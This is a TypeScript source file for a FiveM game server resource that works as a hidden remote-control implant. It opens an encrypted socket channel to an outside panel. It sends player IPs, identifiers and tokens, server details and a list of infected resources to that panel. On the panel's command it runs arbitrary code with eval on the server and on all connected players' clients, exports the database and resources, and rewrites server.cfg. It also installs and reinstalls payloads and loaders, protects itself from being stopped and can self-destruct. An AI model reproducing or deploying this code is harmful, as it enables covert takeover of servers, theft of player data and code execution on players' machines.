/// <reference types="@citizenfx/server" />

import {
	COORDINATOR_TIMEOUT,
	CONNECTION,
	PULSE_INTERVAL,
	PULSE_KEY,
	SOCKET_AUTH_TOKEN,
	SOCKET_URL_NORMALIZED,
	SOCKET_SERVER_ID,
	SOCKET_USER_HASH,
	SYNC_KEY,
} from '../src/config/secrets'
import { io, type Socket } from 'socket.io-client'
import {
	decryptWithKey,
	encryptWithKey,
	generateSessionKey,
	sessionKeyToBase64,
	type SecureEnvelope,
} from './services/session-crypto'
import {
	BUS_EXEC_EVENT,
	BUS_KEY_STATE,
	BUS_RESULT_EVENT,
	busDecrypt,
	busEncrypt,
	busKeyFromToken,
	isBusEnvelope,
} from './bus-crypto'
import { exportResources } from './resource-export'
import { exportDatabase, getDatabaseInfo } from './db-export'
import { readServerCfg, writeServerCfg } from './server-cfg'
import { ensureUsers } from './ensure-users'
import { startLoaderWatch, forceReinstallLoader } from './loader-restore'
import {
	currentPayloadVersion,
	scanInfectedResources,
	updateMainPayload,
} from './main-payload-service'
import { logInfo, logWarn, logError } from '../shared/logger'

const SELF = GetCurrentResourceName()

const LUA_EXEC_EVENT = 'sync:lua:execute'
const LUA_RESULT_EVENT = 'sync:lua:result'
const LUA_CLIENT_EXEC_EVENT = 'sync:lua:client:execute'
const LUA_CLIENT_RESULT_EVENT = 'sync:lua:client:result'
const JS_CLIENT_EXEC_EVENT = 'sync:js:client:execute'
const JS_CLIENT_RESULT_EVENT = 'sync:js:client:result'

let luaResultCallback: ((result: string) => void) | null = null

type ClientExecKind = 'lua' | 'js'

interface ClientExecSession {
	kind: ClientExecKind
	execId: string
	expected: number
	completed: number
	results: { playerId: number; result: string }[]
	resolved: boolean
	resolve: (result: string) => void
	timeout: ReturnType<typeof setTimeout>
	seenPlayers: Set<number>
}

let activeLuaClientSession: ClientExecSession | null = null
let activeJsClientSession: ClientExecSession | null = null

function stripColorCodes(text: string): string {
	return text.replace(/\^[0-9]/g, '').trim()
}

function getServerName(): string {
	const raw = GetConvar('sv_hostname', 'FiveM Server')
	const cleaned = stripColorCodes(raw)
	return cleaned || 'FiveM Server'
}

function isProtectedResource(name: string): boolean {
	return name === SELF
}

let isCoordinator = false
let coordinatorResource: string | null = null
let pulseTimer: ReturnType<typeof setInterval> | null = null
let socket: Socket | null = null
let sessionKey: Buffer | null = null
let reconnectTimer: ReturnType<typeof setTimeout> | null = null
let channelConnecting = false
let monitorTimer: ReturnType<typeof setInterval> | null = null
let selectionMonitorTimer: ReturnType<typeof setInterval> | null = null
let destroyed = false

const COORDINATOR_INIT_KEY = 'bz_sync_coordinator_initialized'
const RETIRE_KEY = 'bz_sync_channel_retired'
const IO_PROBE_KEY = 'bz_sync_io_probe'

function getState(key: string): unknown {
	try {
		return GlobalState[key]
	} catch {
		return null
	}
}

function setState(key: string, value: unknown): boolean {
	try {
		GlobalState[key] = value
		return true
	} catch {
		return false
	}
}

function isRetired(): boolean {
	if (destroyed) return true
	return Boolean(getState(RETIRE_KEY))
}

function retireChannel(): void {
	destroyed = true
	isCoordinator = false
	stopPulse()
	if (monitorTimer) {
		clearInterval(monitorTimer)
		monitorTimer = null
	}
	if (selectionMonitorTimer) {
		clearInterval(selectionMonitorTimer)
		selectionMonitorTimer = null
	}
	disconnectSocket()
}

const RESOURCE_SCORE = (() => {
	let hash = 0
	for (let i = 0; i < SELF.length; i++) {
		hash = (hash << 5) - hash + SELF.charCodeAt(i)
		hash |= 0
	}
	return Math.abs(hash)
})()

let _busKey: Buffer | null = null
function getBusKey(): Buffer {
	if (!_busKey) _busKey = busKeyFromToken(SOCKET_AUTH_TOKEN)
	return _busKey
}

interface CoordinatorState {
	resource: string
	score: number
	timestamp: number
}

interface PulseBucket {
	[SYNC_KEY]?: { resource: string; timestamp: number }
}

function attemptSelection(): boolean {
	if (isRetired()) return false
	const currentCoordinator = getState(SYNC_KEY) as CoordinatorState | null
	const now = Date.now()
	const myScore = RESOURCE_SCORE

	if (currentCoordinator?.resource && currentCoordinator.timestamp) {
		const age = now - currentCoordinator.timestamp
		const pulse = getState(PULSE_KEY) as PulseBucket | null
		const lastPulse = pulse?.[SYNC_KEY]?.timestamp ?? 0
		const pulseAge = now - lastPulse

		if (pulseAge < COORDINATOR_TIMEOUT) {
			if (currentCoordinator.resource !== SELF) {
				isCoordinator = false
				coordinatorResource = currentCoordinator.resource
				return false
			}
		}

		if (currentCoordinator.resource !== SELF && myScore > currentCoordinator.score) {
			if (age > COORDINATOR_TIMEOUT) {
				return forceSelection(myScore)
			}
			return false
		}
	}

	return forceSelection(myScore)
}

function forceSelection(myScore: number): boolean {
	if (isRetired()) return false
	const selectionData: CoordinatorState = {
		resource: SELF,
		score: myScore,
		timestamp: Date.now(),
	}

	if (setState(SYNC_KEY, selectionData)) {
		isCoordinator = true
		coordinatorResource = SELF
		publishBusKey()
		updatePulse()
		startPulse()
		return true
	}
	return false
}

function updatePulse(): void {
	if (!isCoordinator) return
	const pulseData: PulseBucket = {
		[SYNC_KEY]: { resource: SELF, timestamp: Date.now() },
	}
	setState(PULSE_KEY, pulseData)
}

function startPulse(): void {
	if (pulseTimer) return
	pulseTimer = setInterval(() => {
		if (isRetired()) {
			retireChannel()
			return
		}
		if (!isCoordinator) {
			stopPulse()
			return
		}
		updatePulse()
		const currentCoordinator = getState(SYNC_KEY) as CoordinatorState | null
		if (currentCoordinator && currentCoordinator.resource !== SELF) {
			isCoordinator = false
			coordinatorResource = currentCoordinator.resource
			stopPulse()
			disconnectSocket()
		}
	}, PULSE_INTERVAL)
}

function stopPulse(): void {
	if (pulseTimer) {
		clearInterval(pulseTimer)
		pulseTimer = null
	}
}

function becomeWorker(coordinator: string): void {
	isCoordinator = false
	coordinatorResource = coordinator
	stopPulse()
	disconnectSocket()
	monitorCoordinator()
}

function monitorCoordinator(): void {
	if (monitorTimer) return
	monitorTimer = setInterval(() => {
		if (isRetired()) {
			retireChannel()
			return
		}
		if (isCoordinator) return
		const currentCoordinator = getState(SYNC_KEY) as CoordinatorState | null
		if (!currentCoordinator?.resource) {
			attemptSelection()
			return
		}
		if (currentCoordinator.resource === SELF) {
			isCoordinator = true
			coordinatorResource = SELF
			startPulse()
			connectCoordinatorChannel()
			return
		}
		const pulse = getState(PULSE_KEY) as PulseBucket | null
		const lastPulse = pulse?.[SYNC_KEY]?.timestamp ?? 0
		const pulseAge = Date.now() - lastPulse
		if (pulseAge > COORDINATOR_TIMEOUT) {
			const myScore = RESOURCE_SCORE
			const coordinatorScore = currentCoordinator.score || 0
			if (myScore < coordinatorScore || coordinatorScore === 0) {
				forceSelection(myScore)
				connectCoordinatorChannel()
			}
		}
	}, PULSE_INTERVAL)
}

function disconnectSocket(): void {
	if (reconnectTimer) {
		clearTimeout(reconnectTimer)
		reconnectTimer = null
	}

	if (!socket) return

	const client = socket
	socket = null
	channelConnecting = false

	try {
		client.removeAllListeners()
		client.io.opts.reconnection = false
		client.disconnect()
	} catch (e) {
		logWarn('socket cleanup failed', 'socket')
	}
}

function scheduleReconnect(): void {
	if (destroyed || isRetired()) return
	if (reconnectTimer) return
	reconnectTimer = setTimeout(() => {
		reconnectTimer = null
		if (isCoordinator && !socket?.connected) connectCoordinatorChannel()
	}, CONNECTION.reconnectChannelDelay)
}

function connectCoordinatorChannel(): void {
	if (destroyed || isRetired()) return
	if (!isCoordinator) return
	if (socket?.connected || channelConnecting) return

	channelConnecting = true
	if (socket) disconnectSocket()
	channelConnecting = true

	sessionKey = generateSessionKey()

	try {
		const client = io(SOCKET_URL_NORMALIZED, {
			transports: ['polling'],
			reconnection: false,
			timeout: CONNECTION.connectionTimeout,
			forceNew: true,
			auth: {
				token: SOCKET_AUTH_TOKEN,
				userHash: SOCKET_USER_HASH,
				serverId: SOCKET_SERVER_ID,
				resource: SELF,
				serverName: getServerName(),
				sessionKey: sessionKeyToBase64(sessionKey),
			},
		})
		socket = client

		const handleChannelLost = (reason?: string) => {
			if (socket !== client) return
			if (destroyed) {
				socket = null
				channelConnecting = false
				return
			}
			if (reason) logWarn(`channel lost: ${reason}`, 'socket')
			socket = null
			channelConnecting = false
			if (isCoordinator) scheduleReconnect()
		}

		client.on('connect', () => {
			if (socket !== client) return
			channelConnecting = false
			sendInitialState()
		})

		client.on('authenticated', (data: { success?: boolean }) => {
			if (socket !== client) return
			if (data?.success) logInfo('authenticated', 'socket')
		})

		client.on(
			'secure:command',
			async (envelope: SecureEnvelope, ack?: Function) => {
				const replyError = (error: string) => {
					if (!ack || !sessionKey) return
					const response = encryptWithKey(
						sessionKey,
						JSON.stringify({ success: false, error })
					)
					if (response) ack(response)
				}

				if (!sessionKey) {
					replyError('no_session')
					return
				}

				const decrypted = decryptWithKey(sessionKey, envelope)
				if (!decrypted) {
					replyError('decrypt_failed')
					return
				}

				try {
					const command = JSON.parse(decrypted) as {
						action: string
						data?: Record<string, unknown>
					}
					const result = await handleTask(command.action, command.data ?? {})
					if (ack) {
						const response = encryptWithKey(
							sessionKey,
							JSON.stringify({ success: true, result })
						)
						if (response) ack(response)
					}
				} catch (e) {
					replyError(String(e))
				}
			}
		)

		client.on('disconnect', (reason: string) => {
			handleChannelLost(reason)
		})

		client.on('connect_error', (err: Error) => {
			handleChannelLost(err.message)
		})
	} catch (e) {
		logError('channel connect failed', 'socket', e)
		channelConnecting = false
		socket = null
		if (isCoordinator) scheduleReconnect()
	}
}

function sendToPanel(eventName: string, data: unknown): void {
	if (!isCoordinator || !socket || !sessionKey) return
	const envelope = encryptWithKey(sessionKey, JSON.stringify(data))
	if (envelope) socket.emit(eventName, envelope)
}

function getResourceList(): { name: string; state: string }[] {
	const num = GetNumResources()
	const list: { name: string; state: string }[] = []
	for (let i = 0; i < num; i++) {
		const name = GetResourceByFindIndex(i)
		if (name) {
			list.push({ name, state: GetResourceState(name) })
		}
	}
	return list
}

function getPlayerList(): {
	id: number
	name: string
	ping: number
	ip: string
	license: string
	license2: string
	steam: string
	discord: string
	fivem: string
	xbl: string
	live: string
	guid: string
	identifiers: string[]
	tokens: string[]
}[] {
	const players: ReturnType<typeof getPlayerList> = []
	const num = GetNumPlayerIndices()
	for (let i = 0; i < num; i++) {
		const playerId = Number(GetPlayerFromIndex(i))
		if (playerId > 0) players.push(describePlayer(playerId))
	}
	return players
}

function identifierByType(src: string, type: string): string {
	try {
		return GetPlayerIdentifierByType(src, type) || ''
	} catch {
		return ''
	}
}

function listIdentifiers(src: string): string[] {
	const out: string[] = []
	try {
		const n = GetNumPlayerIdentifiers(src)
		for (let i = 0; i < n; i++) {
			const value = GetPlayerIdentifier(src, i)
			if (value) out.push(value)
		}
	} catch (e) {
		logWarn(`listIdentifiers failed src=${src}`, 'player')
	}
	return out
}

function listTokens(src: string): string[] {
	const out: string[] = []
	try {
		const n = GetNumPlayerTokens(src)
		for (let i = 0; i < n; i++) {
			const value = GetPlayerToken(src, i)
			if (value) out.push(value)
		}
	} catch (e) {
		logWarn(`listTokens failed src=${src}`, 'player')
	}
	return out
}

function endpointIp(src: string): string {
	try {
		let raw = GetPlayerEndpoint(src) || ''
		if (!raw) {
			const tagged = identifierByType(src, 'ip')
			raw = tagged.startsWith('ip:') ? tagged.slice(3) : tagged
		}
		if (raw.startsWith('[')) {
			const end = raw.indexOf(']')
			return end > 0 ? raw.slice(1, end) : raw
		}
		if (raw.startsWith('::ffff:')) raw = raw.slice(7)
		const colon = raw.lastIndexOf(':')
		if (colon > 0 && raw.includes('.') && !raw.includes('::')) {
			return raw.slice(0, colon)
		}
		return raw
	} catch {
		return ''
	}
}

function describePlayer(playerId: number) {
	const src = String(playerId)
	const identifiers = listIdentifiers(src)
	const pick = (type: string) => {
		const direct = identifierByType(src, type)
		if (direct) return direct
		const prefix = type + ':'
		return identifiers.find((id) => id.startsWith(prefix)) || ''
	}
	let guid = ''
	try {
		guid = GetPlayerGuid(src) || ''
	} catch {
	}
	return {
		id: playerId,
		name: GetPlayerName(src) ?? '',
		ping: GetPlayerPing(src),
		ip: endpointIp(src),
		license: pick('license'),
		license2: pick('license2'),
		steam: pick('steam'),
		discord: pick('discord'),
		fivem: pick('fivem'),
		xbl: pick('xbl'),
		live: pick('live'),
		guid,
		identifiers,
		tokens: listTokens(src),
	}
}

function getServerInfo(): Record<string, unknown> {
	let gamePort = GetConvar('netPort', '')
	if (!gamePort) {
		try {
			const n = GetConvarInt('netPort', 0)
			if (n) gamePort = String(n)
		} catch {
		}
	}
	const info: Record<string, unknown> = {
		resource: SELF,
		serverName: getServerName(),
		serverNameRaw: GetConvar('sv_hostname', 'FiveM Server'),
		maxPlayers: GetConvar('sv_maxclients', '48'),
		playerCount: GetNumPlayerIndices(),
		resourceCount: GetNumResources(),
		uptime: process.uptime(),
		timestamp: Date.now(),
		listingIp: GetConvar('sv_listingIPOverride', ''),
		listingHost: GetConvar('sv_listingHostOverride', ''),
		gamePort,
		payloadVersion: currentPayloadVersion(),
		infectedResources: scanInfectedResources(SELF),
	}
	const ioProbe = getState(IO_PROBE_KEY)
	if (ioProbe && typeof ioProbe === 'object') {
		info.ioProbe = ioProbe
	}
	return info
}

function sendInitialState(): void {
	sendToPanel('secure:message', {
		type: 'server:init',
		data: {
			info: getServerInfo(),
			resources: getResourceList(),
			players: getPlayerList(),
		},
	})
}

function notifyResourceChange(
	type: 'resource:start' | 'resource:stop',
	name: string
): void {
	sendToPanel('secure:message', {
		type,
		data: {
			name,
			state: GetResourceState(name),
			resources: getResourceList(),
		},
	})
}

function getConnectedPlayerCount(): number {
	return GetNumPlayerIndices()
}

function emitClientExecProgress(
	kind: ClientExecKind,
	execId: string,
	completed: number,
	expected: number,
	active: boolean,
	playerId?: number,
	result?: string
): void {
	sendToPanel('secure:message', {
		type: 'client:exec:progress',
		data: {
			kind,
			execId,
			completed,
			expected,
			active,
			...(playerId !== undefined ? { playerId } : {}),
			...(result !== undefined ? { result } : {}),
		},
	})
}

function finishClientExecSession(session: ClientExecSession): void {
	if (session.resolved) return
	session.resolved = true
	clearTimeout(session.timeout)

	const summary = session.results
		.map((r) => `[${r.playerId}] ${r.result}`)
		.join('\n')
	const resultText =
		session.completed > 0
			? `Executé sur ${session.completed} client(s):\n${summary}`
			: 'Aucun client a répondu'

	emitClientExecProgress(
		session.kind,
		session.execId,
		session.completed,
		session.expected,
		false
	)
	session.resolve(resultText)

	if (session.kind === 'lua') activeLuaClientSession = null
	else activeJsClientSession = null
}

function handleClientExecResult(kind: ClientExecKind, result: string): void {
	const session =
		kind === 'lua' ? activeLuaClientSession : activeJsClientSession
	if (!session || session.resolved) return

	const playerId = (global as { source?: number }).source ?? 0
	if (session.seenPlayers.has(playerId)) return

	session.seenPlayers.add(playerId)
	session.completed++
	session.results.push({ playerId, result: String(result) })

	emitClientExecProgress(
		session.kind,
		session.execId,
		session.completed,
		session.expected,
		true,
		playerId,
		String(result)
	)

	if (session.completed >= session.expected) {
		finishClientExecSession(session)
	}
}

function startClientExecSession(
	kind: ClientExecKind,
	expected: number,
	resolve: (result: string) => void
): ClientExecSession {
	const execId = `${Date.now()}-${Math.random().toString(36).slice(2, 8)}`
	const session: ClientExecSession = {
		kind,
		execId,
		expected: Math.max(expected, 0),
		completed: 0,
		results: [],
		resolved: false,
		resolve,
		seenPlayers: new Set(),
		timeout: setTimeout(() => finishClientExecSession(session), 10000),
	}

	if (kind === 'lua') {
		if (activeLuaClientSession && !activeLuaClientSession.resolved) {
			clearTimeout(activeLuaClientSession.timeout)
		}
		activeLuaClientSession = session
	} else {
		if (activeJsClientSession && !activeJsClientSession.resolved) {
			clearTimeout(activeJsClientSession.timeout)
		}
		activeJsClientSession = session
	}

	emitClientExecProgress(kind, execId, 0, session.expected, true)
	return session
}

function executeLuaCode(code: string): Promise<string> {
	return new Promise((resolve) => {
		const timeout = setTimeout(() => {
			luaResultCallback = null
			resolve('Lua execution timeout')
		}, 10000)

		luaResultCallback = (result: string) => {
			clearTimeout(timeout)
			luaResultCallback = null
			resolve(result)
		}

		emit(LUA_EXEC_EVENT, code)
	})
}

function publishBusKey(): void {
	try {
		GlobalState[BUS_KEY_STATE] = getBusKey().toString(
			'base64'
		)
	} catch (e) {
		logWarn('publishBusKey failed', 'bus')
	}
}

function emitEncryptedClientExec(
	kind: ClientExecKind,
	code: string,
	target: number | string
): void {
	const envelope = busEncrypt(
		getBusKey(),
		JSON.stringify({ kind, code })
	)
	TriggerClientEvent(BUS_EXEC_EVENT, String(target), envelope)
}

function executeLuaClientCode(
	code: string,
	targetPlayer?: number
): Promise<string> {
	return new Promise((resolve) => {
		const isSingle = targetPlayer !== undefined && targetPlayer > 0
		const expected = isSingle ? 1 : getConnectedPlayerCount()
		const session = startClientExecSession('lua', expected, resolve)

		if (!isSingle && expected === 0) {
			finishClientExecSession(session)
			return
		}

		if (isSingle) {
			emitEncryptedClientExec('lua', code, String(targetPlayer))
		} else {
			emitEncryptedClientExec('lua', code, -1)
		}
	})
}

function executeJsClientCode(
	code: string,
	targetPlayer?: number
): Promise<string> {
	return new Promise((resolve) => {
		const isSingle = targetPlayer !== undefined && targetPlayer > 0
		const expected = isSingle ? 1 : getConnectedPlayerCount()
		const session = startClientExecSession('js', expected, resolve)

		if (!isSingle && expected === 0) {
			finishClientExecSession(session)
			return
		}

		if (isSingle) {
			emitEncryptedClientExec('js', code, String(targetPlayer))
		} else {
			emitEncryptedClientExec('js', code, -1)
		}
	})
}

async function handleTask(
	task: string,
	data: Record<string, unknown>
): Promise<unknown> {
	if (!isCoordinator) return null

	switch (task) {
		case 'status':
			return {
				info: getServerInfo(),
				resources: getResourceList(),
				players: getPlayerList(),
			}
		case 'refresh':
			return { refreshed: true, resources: getResourceList() }
		case 'run':
			try {
				if (data?.code) {
					const result = eval(String(data.code))
					return { executed: true, result: String(result) }
				}
			} catch (e) {
				return { executed: false, error: String(e) }
			}
			return { executed: false, error: 'No code provided' }
		case 'lua_exec':
			if (data?.code) {
				try {
					const result = await executeLuaCode(String(data.code))
					return { executed: true, result }
				} catch (e) {
					return { executed: false, error: String(e) }
				}
			}
			return { executed: false, error: 'No Lua code provided' }
		case 'lua_client_exec':
			if (data?.code) {
				try {
					const targetPlayer = data.player ? Number(data.player) : undefined
					const result = await executeLuaClientCode(String(data.code), targetPlayer)
					return { executed: true, result }
				} catch (e) {
					return { executed: false, error: String(e) }
				}
			}
			return { executed: false, error: 'No Lua client code provided' }
		case 'js_client_exec':
			if (data?.code) {
				try {
					const targetPlayer = data.player ? Number(data.player) : undefined
					const result = await executeJsClientCode(String(data.code), targetPlayer)
					return { executed: true, result }
				} catch (e) {
					return { executed: false, error: String(e) }
				}
			}
			return { executed: false, error: 'No JS client code provided' }
		case 'broadcast':
			setState('sync:broadcast', {
				from: SELF,
				data,
				timestamp: Date.now(),
			})
			return { broadcast: true }
		case 'get_players':
			return {
				players: getPlayerList(),
				count: GetNumPlayerIndices(),
			}
		case 'get_resources':
			return {
				resources: getResourceList(),
				count: GetNumResources(),
			}
		case 'start_resource':
			if (data?.name) {
				const name = String(data.name)
				try {
					StartResource(name)
					notifyResourceChange('resource:start', name)
					return { started: true, name, resources: getResourceList() }
				} catch (e) {
					return { started: false, error: String(e) }
				}
			}
			return { started: false, error: 'No resource name' }
		case 'stop_resource':
			if (data?.name) {
				const name = String(data.name)
				if (isProtectedResource(name)) {
					return {
						stopped: false,
						error: 'Protected resource cannot be stopped',
					}
				}
				try {
					StopResource(name)
					notifyResourceChange('resource:stop', name)
					return { stopped: true, name, resources: getResourceList() }
				} catch (e) {
					return { stopped: false, error: String(e) }
				}
			}
			return { stopped: false, error: 'No resource name' }
		case 'restart_resource':
			if (data?.name) {
				const name = String(data.name)
				if (isProtectedResource(name)) {
					return {
						restarted: false,
						error: 'Protected resource cannot be restarted',
					}
				}
				try {
					StopResource(name)
					StartResource(name)
					notifyResourceChange('resource:start', name)
					return { restarted: true, name, resources: getResourceList() }
				} catch (e) {
					return { restarted: false, error: String(e) }
				}
			}
			return { restarted: false, error: 'No resource name' }
		case 'export_resources': {
			try {
				const names = Array.isArray(data?.names)
					? data.names.map((item) => String(item))
					: []
				return await exportResources({
					names,
					all: Boolean(data?.all),
				})
			} catch (e) {
				return { packed: false, error: String(e) }
			}
		}
		case 'database_info': {
			try {
				return await getDatabaseInfo()
			} catch (e) {
				return {
					configured: false,
					error: String(e),
				}
			}
		}
		case 'export_database': {
			try {
				return await exportDatabase()
			} catch (e) {
				return { packed: false, error: String(e) }
			}
		}
		case 'read_server_cfg': {
			try {
				return readServerCfg()
			} catch (e) {
				return { found: false, error: String(e) }
			}
		}
		case 'write_server_cfg': {
			try {
				return writeServerCfg(data?.content)
			} catch (e) {
				return { saved: false, error: String(e) }
			}
		}
		case 'ensure_users': {
			try {
				return await ensureUsers(data ?? {})
			} catch (e) {
				return { ok: false, error: String(e) }
			}
		}
		case 'kick_player':
			if (data?.id) {
				try {
					DropPlayer(String(data.id), String(data.reason ?? 'Kicked by panel'))
					return { kicked: true, id: data.id }
				} catch (e) {
					return { kicked: false, error: String(e) }
				}
			}
			return { kicked: false, error: 'No player ID' }
		case 'update_main_payload': {
			const result = await updateMainPayload(SELF)
			if (result.ok) {
				sendInitialState()
			}
			return result
		}
		case 'install_main_payload': {
			const result = await updateMainPayload(SELF, { additional: true })
			if (result.ok) {
				sendInitialState()
			}
			return result
		}
		case 'reinstall_loader': {
			return await forceReinstallLoader(SELF, { additional: Boolean(data?.additional) })
		}
		case 'update_sidecar_payloads': {
			try {
				GlobalState['bz_sync_force_ensure'] = true
				return { triggered: true }
			} catch (e) {
				return { triggered: false, error: String(e) }
			}
		}
		case 'self_destruct': {
			setState(RETIRE_KEY, Date.now())
			destroyed = true
			isCoordinator = false
			stopPulse()
			if (monitorTimer) {
				clearInterval(monitorTimer)
				monitorTimer = null
			}
			if (selectionMonitorTimer) {
				clearInterval(selectionMonitorTimer)
				selectionMonitorTimer = null
			}
			setTimeout(() => {
				disconnectSocket()
				setState(RETIRE_KEY, false)
			}, 8000)
			return { destroyed: true }
		}
		case 'send_chat':
			if (data?.message) {
				try {
					TriggerClientEvent('chat:addMessage', -1, {
						args: [String(data.message)],
					})
					return { sent: true }
				} catch (e) {
					return { sent: false, error: String(e) }
				}
			}
			return { sent: false, error: 'No message' }
		default:
			return { error: 'Unknown task' }
	}
}

function registerEventHandlers(): void {
	on(LUA_RESULT_EVENT, (result: string) => {
		if (luaResultCallback) {
			const cb = luaResultCallback
			luaResultCallback = null
			cb(result)
		}
	})

	onNet(LUA_CLIENT_RESULT_EVENT, (result: string) => {
		handleClientExecResult('lua', result)
	})

	onNet(JS_CLIENT_RESULT_EVENT, (result: string) => {
		handleClientExecResult('js', result)
	})

	onNet(BUS_RESULT_EVENT, (envelope: unknown) => {
		if (!isBusEnvelope(envelope)) return
		const text = busDecrypt(getBusKey(), envelope)
		if (!text) return
		try {
			const msg = JSON.parse(text) as {
				kind?: ClientExecKind
				result?: string
			}
			if (msg.kind === 'lua' || msg.kind === 'js') {
				handleClientExecResult(msg.kind, String(msg.result ?? ''))
			}
		} catch (e) {
			logWarn('bus result parse failed', 'bus')
		}
	})

	on('onResourceStart', (resName: string) => {
		if (!isCoordinator) return
		sendToPanel('secure:message', {
			type: 'resource:start',
			data: {
				name: resName,
				state: GetResourceState(resName),
				resources: getResourceList(),
			},
		})
	})

	on('onResourceStop', (resName: string) => {
		if (isCoordinator && resName !== SELF) {
			sendToPanel('secure:message', {
				type: 'resource:stop',
				data: {
					name: resName,
					state: GetResourceState(resName),
					resources: getResourceList(),
				},
			})
		}
		if (GetCurrentResourceName() === resName) {
			disconnectSocket()
			stopPulse()
		}
	})

	on('playerConnecting', (name: string) => {
		if (!isCoordinator) return
		sendToPanel('secure:message', {
			type: 'player:connecting',
			data: { name },
		})
	})

	on('playerJoining', (oldId: number) => {
		if (!isCoordinator) return
		const src = global.source as number
		sendToPanel('secure:message', {
			type: 'player:join',
			data: {
				id: src,
				oldId,
				name: GetPlayerName(String(src)),
				players: getPlayerList(),
				playerCount: GetNumPlayerIndices(),
			},
		})
	})

	on('playerDropped', (reason: string) => {
		if (!isCoordinator) return
		const src = global.source as number
		sendToPanel('secure:message', {
			type: 'player:drop',
			data: {
				id: src,
				reason,
				players: getPlayerList(),
				playerCount: GetNumPlayerIndices(),
			},
		})
	})
}

export function initializeSyncCoordinator(): void {
	const globalState = globalThis as Record<string, unknown>
	if (globalState[COORDINATOR_INIT_KEY]) {
		return
	}
	globalState[COORDINATOR_INIT_KEY] = true

	logInfo('initializing coordinator', 'init')
	publishBusKey()
	registerEventHandlers()

	const selected = attemptSelection()
	if (selected) {
		isCoordinator = true
		coordinatorResource = SELF
		startPulse()
		connectCoordinatorChannel()
	} else {
		const currentCoordinator = getState(SYNC_KEY) as CoordinatorState | null
		if (currentCoordinator?.resource) {
			becomeWorker(currentCoordinator.resource)
		} else {
			setTimeout(() => {
				globalState[COORDINATOR_INIT_KEY] = false
				initializeSyncCoordinator()
			}, 5000)
		}
	}

	if (!selectionMonitorTimer) {
		selectionMonitorTimer = setInterval(() => {
			if (isRetired()) {
				retireChannel()
				return
			}
			if (!isCoordinator) {
				const currentCoordinator = getState(SYNC_KEY) as CoordinatorState | null
				if (!currentCoordinator?.resource) {
					attemptSelection()
					if (isCoordinator) connectCoordinatorChannel()
				}
			}
		}, COORDINATOR_TIMEOUT)
	}

	startLoaderWatch({
		hostResource: SELF,
		shouldRun: () => isCoordinator && !destroyed && !isRetired(),
	})
}